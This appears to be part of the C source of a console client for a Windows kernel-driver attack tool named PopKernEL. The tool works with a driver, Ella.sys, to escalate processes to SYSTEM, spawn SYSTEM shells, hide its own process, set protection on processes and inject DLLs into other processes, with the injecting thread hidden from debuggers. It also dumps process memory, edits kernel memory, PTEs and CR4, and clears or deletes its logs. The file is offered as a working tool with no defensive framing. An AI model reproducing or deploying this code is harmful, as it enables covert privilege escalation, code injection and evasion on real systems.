            else printf("[-] Failed: %lu\n", GetLastError());
            system("pause"); system("cls"); continue;
        }
        if (c == '5') {
            DWORD ret = 0;
            if (DeviceIoControl(g_driverDev, IOCTL_SOFT_ENABLE, NULL, 0, NULL, 0, &ret, NULL)) printf("[+] Soft-enabled\n");
            else printf("[-] Failed: %lu\n", GetLastError());
            system("pause"); system("cls"); continue;
        }
        if (c == '6') {
            ULONG s = 0; DWORD ret = 0;
            if (DeviceIoControl(g_driverDev, IOCTL_DRIVER_STATUS, NULL, 0, &s, sizeof(s), &ret, NULL)) printf("Driver status: %08X\n", s);
            else printf("[-] Failed: %lu\n", GetLastError());
            system("pause"); system("cls"); continue;
        }
        if (c == '1' || c == '2' || c == '3') {
            TARGET_LIST tg;
            if (!TargetSetPrompt(&tg)) { system("pause"); system("cls"); continue; }
            if (c == '1') {
                ProtCtx ctx = { ELLA_SELF_PROTECT_VALUE };
                char line[64]; printf("Byte (hex, default %02X): ", ELLA_SELF_PROTECT_VALUE);
                ReadLine(line, sizeof(line));
                if (line[0]) ctx.prot = (UCHAR)strtoul(line, NULL, 16);
                ForEachTarget(&tg, ProtectCb, &ctx, "Protect");
            }
            else if (c == '2') {
                ProtCtx ctx = { 0 };
                ForEachTarget(&tg, ProtectCb, &ctx, "Unprotect");
            }
            else {
                for (size_t i = 0; i < tg.n; i++) {
                    DWORD pid = tg.v[i].pid;
                    ULONG flags = GetProcessFlags(pid);
                    UCHAR prot = 0; BOOL haveProt = GetProtectionByte(pid, &prot);
                    printf("  %-8lu %-30ls flags=%08X  H=%d P=%d S=%d E=%d",
                        pid, tg.v[i].name, flags,
                        !!(flags & PFLAG_HIDDEN), !!(flags & PFLAG_PROTECTED),
                        !!(flags & PFLAG_SUSPENDED), !!(flags & PFLAG_ELEVATED));
                    if (haveProt) printf("  prot=%02X\n", prot); else printf("  prot=?\n");
                }
            }
            TL_Free(&tg);
            system("pause"); system("cls"); continue;
        }
        system("cls");
    }
}

void ElevateMenu(void) {
    system("cls");
    for (;;) {
        printf("=== Elevate / De-elevate ===\n");
        printf("  [1] Elevate PID to SYSTEM\n");
        printf("  [2] De-elevate PID\n");
        printf("  [3] Elevate self\n");
        printf("  [S] Spawn SYSTEM shell\n");
        printf("  [N] Spawn normal shell\n");
        printf("  [B] Back\n");
        printf("> ");
        char c = ReadChar();
        if (c == 'B' || c == 'b') return;
        if (c == 'S' || c == 's') { SpawnShell(TRUE); system("pause"); system("cls"); continue; }
        if (c == 'N' || c == 'n') { SpawnShell(FALSE); system("pause"); system("cls"); continue; }
        if (c == '3') {
            if (ElevateSelfToSystem()) printf("[+] Elevate IOCTL sent\n"); else printf("[-] Failed: %lu\n", GetLastError());
            g_cachedIsSystemValid = FALSE; system("pause"); system("cls"); continue;
        }
        if (c == '1' || c == '2') {
            TARGET_LIST tg;
            if (!TargetSetPrompt(&tg)) { system("pause"); system("cls"); continue; }
            ForEachTarget(&tg, (c == '1') ? ElevateCb : DeElevateCb, NULL,
                (c == '1') ? "Elevate" : "De-elevate");
            TL_Free(&tg);
            system("pause"); system("cls"); continue;
        }
        system("cls");
    }
}

void LogsMenu(void) {
    system("cls");
    for (;;) {
        printf("=== Logs ===\n");
        printf("  [1] Toggle driver file logging (currently %s)\n", g_LogToFile ? "ON" : "OFF");
        printf("  [2] View log (notepad)\n");
        printf("  [3] Clear log (truncate)\n");
        printf("  [4] Delete log file\n");
        printf("  [5] Log status\n");
        printf("  [B] Back\n");
        printf("> ");
        char c = ReadChar();
        if (c == 'B' || c == 'b') return;
        switch (c) {
        case '1': LogToggle(); break;
        case '2': ShellExecuteW(NULL, L"open", L"notepad.exe", L"C:\\Windows\\Temp\\Ella.log", NULL, SW_SHOWNORMAL); break;
        case '3': { DWORD ret = 0; if (DeviceIoControl(g_driverDev, IOCTL_CLEAR_LOG, NULL, 0, NULL, 0, &ret, NULL)) printf("[+] Cleared\n"); else printf("[-] Failed: %lu\n", GetLastError()); break; }
        case '4': { DWORD ret = 0; if (DeviceIoControl(g_driverDev, IOCTL_DELETE_LOG, NULL, 0, NULL, 0, &ret, NULL)) printf("[+] Deleted\n"); else printf("[-] Failed: %lu\n", GetLastError()); break; }
        case '5': {
            ULONG s = 0; DWORD ret = 0;
            if (DeviceIoControl(g_driverDev, IOCTL_LOG_STATUS, NULL, 0, &s, sizeof(s), &ret, NULL)) {
                printf("    Logging enabled: %s\n", (s & 0x01) ? "yes" : "no");
                printf("    File open:       %s\n", (s & 0x02) ? "yes" : "no");
            }
            else printf("[-] Failed: %lu\n", GetLastError());
            break;
        }
        default: break;
        }
        system("pause"); system("cls");
    }
}

/* ================================================================ */
/* Main menu                                                       */
/* ================================================================ */
void MainMenu(void) {
    system("cls");
    for (;;) {
        printf("  PopKernEL beta\n");
        printf("  [1] Protection\n");
        printf("  [2] Elevate / De-elevate\n");
        printf("  [3] Process Viewer\n");
        printf("  [4] Drivers\n");
        printf("  [5] Boot config\n");
        printf("  [6] Logs\n");
        printf("  [7] Memory (read / write / PTE / physical / CR4)\n");
        printf("  [M] Deny list\n");
        printf("  [L] Launch process\n");
        printf("  [S] Spawn shell (SYSTEM)\n");
        printf("  [N] Spawn shell\n");
        printf("  [Q] Quit\n");
        printf("================================================================\n");
        printf("> ");
        char choice = ReadChar();
        switch (choice) {
        case '1': ProtectionMenu(); break;
        case '2': ElevateMenu(); break;
        case '3': ProcessViewerMenu(); break;
        case '4': DriversMenu(); break;
        case '5': BootConfigMenu(); break;
        case '6': LogsMenu(); break;
        case '7': RWXMenu(); break;
        case 'M': case 'm': DenyMenu(); break;
        case 'L': case 'l': LaunchProcessMenu(); break;
        case 'S': case 's': SpawnShell(TRUE); system("pause"); break;
        case 'N': case 'n': SpawnShell(FALSE); system("pause"); break;
        case 'Q': case 'q': return;
        default: break;
        }
        system("cls");
    }
}

/* ================================================================ */
/* Deny list                                                       */
/* ================================================================ */
void DenyMenu(void) {
    char line[512];
    for (;;) {
        printf("\n=== DENY LIST ===\n");
        printf("[A]dd [R]emove [C]lear all [B]ack\nSelect > ");
        ReadLine(line, sizeof(line));
        char c = (char)tolower((unsigned char)line[0]);
        if (c == 'b' || c == 0) return;
        if (c == 'c') {
            printf("Type 'yes' to clear: "); ReadLine(line, sizeof(line));
            if (_stricmp(line, "yes") == 0) {
                if (ClearDenyList()) printf("[+] Cleared\n"); else printf("[-] Failed: %lu\n", GetLastError());
            }
            system("pause"); system("cls"); continue;
        }
        if (c == 'a' || c == 'r') {
            printf("Path to %s (e.g. C:\\Windows\\System32\\bad.exe): ", c == 'a' ? "deny" : "remove");
            ReadLine(line, sizeof(line)); TrimStr(line);
            if (!line[0]) { printf("[-] Empty\n"); system("pause"); system("cls"); continue; }
            wchar_t wdos[MAX_PATH];
            if (mbstowcs(wdos, line, MAX_PATH) == (size_t)-1) { printf("[-] Path conversion failed\n"); system("pause"); system("cls"); continue; }
            wdos[MAX_PATH - 1] = 0;
            wchar_t suffix[DENY_NAME_LEN];
            if (!DosPathToNtSuffix(wdos, suffix, DENY_NAME_LEN)) { printf("[-] Need drive-letter path\n"); system("pause"); system("cls"); continue; }
            BOOL ok = SetDenyPath(suffix, c == 'a');
            if (ok) printf("[+] %s: %ls\n", c == 'a' ? "Added" : "Removed", suffix);
            else    printf("[-] Failed: %lu\n", GetLastError());
            system("pause"); system("cls");
        }
        system("cls");
    }
}

/* ================================================================ */
/* DLL injection                                                   */
/* ================================================================ */
static BOOL EnableDebugPriv(void) {
    HANDLE hTok;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hTok)) return FALSE;
    LUID luid;
    if (!LookupPrivilegeValueW(NULL, SE_DEBUG_NAME, &luid)) { CloseHandle(hTok); return FALSE; }
    TOKEN_PRIVILEGES tp = { 0 };
    tp.PrivilegeCount = 1; tp.Privileges[0].Luid = luid; tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = AdjustTokenPrivileges(hTok, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hTok); return ok && GetLastError() == ERROR_SUCCESS;
}
static LPTHREAD_START_ROUTINE ResolveRemoteLoadLibraryW(DWORD pid) {
    HMODULE k32Local = GetModuleHandleW(L"kernel32.dll");
    if (!k32Local) return NULL;
    BYTE* localLl = (BYTE*)GetProcAddress(k32Local, "LoadLibraryW");
    if (!localLl) return NULL;
    DWORD64 rva = (DWORD64)localLl - (DWORD64)k32Local;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return NULL;
    MODULEENTRY32W me; me.dwSize = sizeof(me); DWORD64 remoteK32 = 0;
    if (Module32FirstW(snap, &me)) {
        do { if (_wcsicmp(me.szModule, L"kernel32.dll") == 0) { remoteK32 = (DWORD64)me.modBaseAddr; break; } } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    if (!remoteK32) return NULL;
    return (LPTHREAD_START_ROUTINE)(remoteK32 + rva);
}

BOOL InjectDLLs(DWORD pid, int idx) {
    if (pid == 0 || pid == 4 || pid == GetCurrentProcessId()) {
        printf("[-] Refusing self/system/idle\n");
        return FALSE;
    }

    if (g_dllCount == 0) DiscoverDLLs();
    if (g_dllCount == 0) {
        printf("[-] No DLLs in %s\n", TEMP_DIR);
        return FALSE;
    }

    wchar_t pn[MAX_PATH];
    GetProcessName(pid, pn, MAX_PATH);
    printf("[*] Injecting into %lu (%ls)\n", pid, pn);

    ARCH targetArch = ARCH_UNKNOWN;
    HANDLE hQ = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (hQ) {
        targetArch = GetProcessArch(hQ);
        CloseHandle(hQ);
    }

    int first, last;
    if (idx == -1) {
        first = 0;
        last = g_dllCount - 1;
    }
    else if (idx >= 0 && idx < g_dllCount) {
        first = last = idx;
    }
    else return FALSE;

    int any = 0;
    for (int d = first; d <= last; d++) {
        ARCH dllArch = GetPeArchFromFile(g_dlls[d]);
        if (dllArch != ARCH_UNKNOWN && targetArch != ARCH_UNKNOWN && dllArch != targetArch) {
            printf("[-] %s -> SKIP (arch mismatch dll=%s target=%s)\n", g_dlls[d], ArchName(dllArch), ArchName(targetArch));
            continue;
        }

        if (InjectViaKernel(pid, g_dlls[d])) {
            printf("[+] %s -> OK (Verified in target)\n", g_dlls[d]);
            any = 1;
        }
        else {
            printf("[-] %s -> FAILED\n", g_dlls[d]);
        }
    }
    return any != 0;
}

static BOOL InjectUserMode(DWORD pid, const wchar_t* dll) {
    EnableDebugPriv();
    HANDLE hProc = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, FALSE, pid);
    if (!hProc) { printf("    (user inject: OpenProcess failed: %lu)\n", GetLastError()); return FALSE; }
    LPTHREAD_START_ROUTINE remoteLl = ResolveRemoteLoadLibraryW(pid);
    if (!remoteLl) { printf("    (user inject: no remote LoadLibraryW)\n"); CloseHandle(hProc); return FALSE; }
    SIZE_T bytes = (wcslen(dll) + 1) * sizeof(wchar_t);
    LPVOID remoteBuf = VirtualAllocEx(hProc, NULL, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remoteBuf) { CloseHandle(hProc); return FALSE; }
    if (!WriteProcessMemory(hProc, remoteBuf, dll, bytes, NULL)) { VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE); CloseHandle(hProc); return FALSE; }
    HANDLE hThread = NULL;
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    pNtCreateThreadEx NtCreateThreadEx = ntdll ? (pNtCreateThreadEx)GetProcAddress(ntdll, "NtCreateThreadEx") : NULL;
    if (NtCreateThreadEx) {
        NTSTATUS st = NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hProc, (PVOID)remoteLl, remoteBuf,
            THREAD_CREATE_FLAGS_HIDE_FROM_DEBUGGER, 0, 0, 0, NULL);
        if (!NT_SUCCESS(st) || !hThread) hThread = NULL;
    }
    if (!hThread) {
        hThread = CreateRemoteThread(hProc, NULL, 0, remoteLl, remoteBuf, 0, NULL);
        if (!hThread) { VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE); CloseHandle(hProc); return FALSE; }
    }
    WaitForSingleObject(hThread, 15000);
    DWORD exitCode = 0; GetExitCodeThread(hThread, &exitCode);
    BOOL ok = (exitCode != 0);
    CloseHandle(hThread); VirtualFreeEx(hProc, remoteBuf, 0, MEM_RELEASE); CloseHandle(hProc);
    return ok;
}
static BOOL InjectViaKernel(DWORD pid, const char* dll) {
    wchar_t w[MAX_PATH];
    if (mbstowcs(w, dll, MAX_PATH) == (size_t)-1) return FALSE;
    w[MAX_PATH - 1] = 0;

    if (g_driverDev != INVALID_HANDLE_VALUE) {
        INJECT_REQ r = { 0 };
        r.Pid = (HANDLE)(ULONG_PTR)pid;

        if (swprintf_s(r.DllPath, 260, L"%ls", w) >= 0) {
            BOOLEAN loadedSuccessfully = FALSE;
            DWORD bytesReturned = 0;

            // Ask the driver to inject and return the verification result
            if (DeviceIoControl(g_driverDev, IOCTL_INJECT_KERNEL, &r, sizeof(r),
                &loadedSuccessfully, sizeof(loadedSuccessfully), &bytesReturned, NULL)) {

                if (loadedSuccessfully) {
                    return TRUE; // Driver verified the DLL is in the PEB
                }
                else {
                    printf("    (kernel inject queued APC but DLL not verified in PEB; trying user mode)\n");
                    // Fall through to user-mode injection as a backup
                }
            }
            else {
                DWORD e = GetLastError();
                if (e != ERROR_ACCESS_DENIED) printf("    (kernel inject IOCTL failed: %lu; trying user mode)\n", e);
                // Fall through to user-mode injection
            }
        }
    }

    // If kernel injection failed or wasn't verified, try user-mode injection
    return InjectUserMode(pid, w);
}

/* ================================================================ */
/* Dump                                                            */
/* ================================================================ */
BOOL DumpProcess(DWORD pid) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    wchar_t name[MAX_PATH]; GetProcessName(pid, name, MAX_PATH);
    if (wcscmp(name, L"<unknown>") == 0) return FALSE;
    WCHAR safe[128] = { 0 }; size_t j = 0;
    for (size_t i = 0; name[i] && j < 127; i++) {
        WCHAR c = name[i];
        if ((c >= L'A' && c <= L'Z') || (c >= L'a' && c <= L'z') ||
            (c >= L'0' && c <= L'9') || c == L'.' || c == L'_' || c == L'-') safe[j++] = c;
        else safe[j++] = L'_';
    }
    safe[j] = 0;
    WCHAR full[MAX_PATH], nt[MAX_PATH + 8];
    swprintf_s(full, MAX_PATH, L"%ls\\dump_%ls_%lu.bin", DUMP_DIR_W, safe, pid);
    swprintf_s(nt, MAX_PATH + 8, L"\\??\\%ls", full);
    HANDLE hP = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!hP) return FALSE;
    REGION_RANGE* r = (REGION_RANGE*)malloc(64 * sizeof(REGION_RANGE));
    if (!r) { CloseHandle(hP); return FALSE; }
    size_t n = 0, cap = 64;
    MEMORY_BASIC_INFORMATION mbi;
    ULONG_PTR addr = 0x10000;
    while (addr < 0x00007FFFFFFFFFFFULL && VirtualQueryEx(hP, (LPCVOID)addr, &mbi, sizeof(mbi))) {
        if (mbi.State == MEM_COMMIT && mbi.RegionSize > 0 && !(mbi.Protect & PAGE_GUARD) && !(mbi.Protect & PAGE_NOACCESS)) {
            if (n == cap) {
                cap *= 2; REGION_RANGE* nr = (REGION_RANGE*)realloc(r, cap * sizeof(REGION_RANGE));
                if (!nr) { free(r); CloseHandle(hP); return FALSE; } r = nr;
            }
            r[n].Base = (ULONG_PTR)mbi.BaseAddress; r[n].Size = mbi.RegionSize; n++;
        }
        addr = (ULONG_PTR)mbi.BaseAddress + mbi.RegionSize;
        if (mbi.RegionSize == 0) addr += 0x1000;
    }
    CloseHandle(hP);
    if (n == 0) { free(r); return FALSE; }
    DWORD inSize = (DWORD)(sizeof(DUMP_REQ) + n * sizeof(REGION_RANGE));
    BYTE* in = (BYTE*)malloc(inSize);
    if (!in) { free(r); return FALSE; }
    DUMP_REQ* req = (DUMP_REQ*)in;
    req->Pid = (HANDLE)(ULONG_PTR)pid; req->RegionCount = (ULONG)n; req->Pad = 0;
    wcsncpy_s(req->OutPath, 260, nt, _TRUNCATE);
    memcpy(in + sizeof(DUMP_REQ), r, n * sizeof(REGION_RANGE));
    free(r);
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(g_driverDev, IOCTL_DUMP_REGIONS, in, inSize, NULL, 0, &ret, NULL);
    free(in);
    if (ok) printf("[+] Dump saved: %ls\n", full); else printf("[-] Dump failed: %lu\n", GetLastError());
    return ok;
}

/* ================================================================ */
/* Uninstall                                                       */
/* ================================================================ */
BOOL Uninstall(void) {
    printf("\n[*] Uninstall\n[!] Driver remains loaded until reboot.\n");
    HKEY k = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE | KEY_WOW64_64KEY, &k) == ERROR_SUCCESS) {
        if (RegDeleteValueW(k, L"PopKernEL") == ERROR_SUCCESS) printf("[+] Run key removed\n");
        RegCloseKey(k);
    }
    if (g_driverDev != INVALID_HANDLE_VALUE) { CloseHandle(g_driverDev); g_driverDev = INVALID_HANDLE_VALUE; }
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (scm) {
        SC_HANDLE svc = OpenServiceA(scm, DRIVER_SVC, SERVICE_STOP | DELETE);
        if (svc) {
            SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss);
            if (DeleteService(svc)) printf("[+] Service marked for deletion\n"); CloseServiceHandle(svc);
        }
        CloseServiceHandle(scm);
    }
    wchar_t sys[MAX_PATH], p[MAX_PATH];
    if (GetSystemDirectoryW(sys, MAX_PATH)) {
        swprintf_s(p, MAX_PATH, L"%ls\\drivers\\Ella.sys", sys);
        if (MoveFileExW(p, NULL, MOVEFILE_DELAY_UNTIL_REBOOT)) printf("[+] Ella.sys scheduled for reboot removal\n");
        swprintf_s(p, MAX_PATH, L"%ls\\Ella.boot", sys); DeleteFileW(p);
    }
    printf("[!] Reboot required.\n");
    return TRUE;
}

/* ================================================================ */
/* Elevation / self-hide helpers                                   */
/* ================================================================ */
static BOOL TryElevateSelf(void) {
    if (IsSystemToken()) return TRUE;
    printf("[*] Elevating to SYSTEM...\n");
    for (int attempt = 0; attempt < 10; attempt++) {
        if (!ElevateSelfToSystem()) { printf("[-] IOCTL_ELEVATE_PROCESS failed: %lu\n", GetLastError()); return FALSE; }
        Sleep(100); g_cachedIsSystemValid = FALSE;
        if (IsSystemToken()) { printf("[+] Running as SYSTEM.\n"); return TRUE; }
    }
    printf("[*] Token swap not visible — re-executing...\n");
    wchar_t self[MAX_PATH], cmd[MAX_PATH + 32];
    if (!GetModuleFileNameW(NULL, self, MAX_PATH)) return FALSE;
    swprintf_s(cmd, MAX_PATH + 32, L"\"%ls\" -elevated", self);
    STARTUPINFOW si = { sizeof(si) }; PROCESS_INFORMATION pi = { 0 };
    if (!CreateProcessW(NULL, cmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        printf("[!] Re-exec failed: %lu\n", GetLastError()); return FALSE;
    }
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    return FALSE;
}
static BOOL TryHideSelf(void) {
    printf("[*] Hiding self...\n");
    for (int attempt = 0; attempt < 40; attempt++) {
        if (HideProcess(GetCurrentProcessId())) { printf("[+] PopKernEL hidden.\n"); return TRUE; }
        DWORD e = GetLastError();
        if (e != ERROR_NOT_SUPPORTED && e != ERROR_INVALID_PARAMETER) { printf("[-] Self-hide failed: %lu\n", e); return FALSE; }
        Sleep(50);
    }
    printf("[!] Self-hide failed after retries.\n"); return FALSE;
}

int ClearLogMode(void) {
    HANDLE h = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { printf("[-] Device open failed: %lu\n", GetLastError()); return 1; }
    DWORD ret = 0;
    if (DeviceIoControl(h, IOCTL_CLEAR_LOG, NULL, 0, NULL, 0, &ret, NULL)) printf("[+] Cleared\n");
    else printf("[-] Failed: %lu\n", GetLastError());
    CloseHandle(h); return 0;
}
int DeleteLogMode(void) {
    HANDLE h = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { printf("[-] Device open failed: %lu\n", GetLastError()); return 1; }
    DWORD ret = 0;
    if (DeviceIoControl(h, IOCTL_DELETE_LOG, NULL, 0, NULL, 0, &ret, NULL)) printf("[+] Deleted\n");
    else printf("[-] Failed: %lu\n", GetLastError());
    CloseHandle(h); return 0;
}
int LogStatusMode(void) {
    HANDLE h = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { printf("[-] Device open failed: %lu\n", GetLastError()); return 1; }
    DWORD ret = 0; ULONG s = 0;
    if (DeviceIoControl(h, IOCTL_LOG_STATUS, NULL, 0, &s, sizeof(s), &ret, NULL)) {
        printf("    Logging enabled: %s\n", (s & 0x01) ? "yes" : "no");
        printf("    File open:       %s\n", (s & 0x02) ? "yes" : "no");
        wchar_t sys[MAX_PATH], path[MAX_PATH];
        if (GetSystemDirectoryW(sys, MAX_PATH)) {
            swprintf_s(path, MAX_PATH, L"%ls\\..\\Temp\\Ella.log", sys);
            WIN32_FILE_ATTRIBUTE_DATA fad;
            if (GetFileAttributesExW(path, GetFileExInfoStandard, &fad)) {
                ULONGLONG sz = ((ULONGLONG)fad.nFileSizeHigh << 32) | fad.nFileSizeLow;
                printf("    File size:       %llu bytes\n", sz);
            }
            else printf("    File size:       (does not exist)\n");
        }
    }
    else printf("[-] Status failed: %lu\n", GetLastError());
    CloseHandle(h); return 0;
}

static BOOL EnablePrivilege(LPCWSTR privName) {
    HANDLE hToken = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return FALSE;

    TOKEN_PRIVILEGES tp = { 0 };
    tp.PrivilegeCount = 1;
    if (!LookupPrivilegeValueW(NULL, privName, &tp.Privileges[0].Luid)) {
        CloseHandle(hToken);
        return FALSE;
    }
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    BOOL ok = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hToken);

    /* AdjustTokenPrivileges returns TRUE even if it fails to enable. */
    return ok && GetLastError() == ERROR_SUCCESS;
}

static DWORD FindSystemProcessPid(LPCWSTR exeName) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe = { 0 };
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;

    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, exeName) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}



/* ================================================================ */
/* main                                                            */
/* ================================================================ */
int main(int argc, char* argv[]) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && (_stricmp(argv[1], "-clearlog") == 0 || _stricmp(argv[1], "--clearlog") == 0)) return ClearLogMode();
    if (argc > 1 && (_stricmp(argv[1], "-dellog") == 0 || _stricmp(argv[1], "--dellog") == 0)) return DeleteLogMode();
    if (argc > 1 && (_stricmp(argv[1], "-logstatus") == 0 || _stricmp(argv[1], "--logstatus") == 0)) return LogStatusMode();
    if (argc > 1 && (_stricmp(argv[1], "-clean") == 0 || _stricmp(argv[1], "--clean") == 0)) return CleanMode();

    BOOL isReExec = (argc > 1 && _stricmp(argv[1], "-elevated") == 0);
    printf("PopKernEL (beta)\n-----------------\n");

    if (!CheckInstallPath()) { printf("[!] Aborting. Move binary or run elevated.\n"); return 1; }
    if (!EnsureDriverReady()) { printf("[!] Driver not ready.\n"); return 1; }

    if (!IsSystemToken()) {
        if (isReExec) { printf("[!] Not SYSTEM even after re-exec. Aborting.\n"); return 1; }
        if (!TryElevateSelf()) return 0;
    }
    else printf("[+] Running as SYSTEM.\n");

    PROC_REQ self = { (HANDLE)(ULONG_PTR)GetCurrentProcessId(), 0, 0,{ 0 } };
    DWORD ret = 0;
    DeviceIoControl(g_driverDev, IOCTL_SET_PROTECTED_PID, &self, sizeof(self), NULL, 0, &ret, NULL);
    SetProcessProtection(GetCurrentProcessId(), ELLA_SELF_PROTECT_VALUE);

    CreateDirectoryW(DUMP_DIR_W, NULL);
    TryHideSelf();

    g_stopEvent = CreateEventW(NULL, TRUE, FALSE, NULL);
    CreateThread(NULL, 0, AutoProtectorThread, NULL, 0, NULL);

    DiscoverDLLs();
    if (g_dllCount) printf("[+] %d DLL(s) in %s\n", g_dllCount, TEMP_DIR);
    /* ---- hypervisor status ---- */
    {
        HYPERVISOR_INFO hv = { 0 };
        if (QueryHypervisor(&hv)) {
            if (hv.Present) {
                if (hv.Vendor[0])
                    printf("[!] Hypervisor detected: %s\n", hv.Vendor);
                else
                    printf("[!] Hypervisor detected (vendor unknown)\n");
            }
            else {
                printf("[+] No hypervisor detected.\n");
            }
        }
        else {
            printf("[?] Hypervisor status unavailable (err %lu)\n", GetLastError());
        }
    }
    /* --------------------------- */

    MainMenu();

    SetEvent(g_stopEvent);
    if (g_driverDev != INVALID_HANDLE_VALUE) CloseHandle(g_driverDev);
    return 0;
}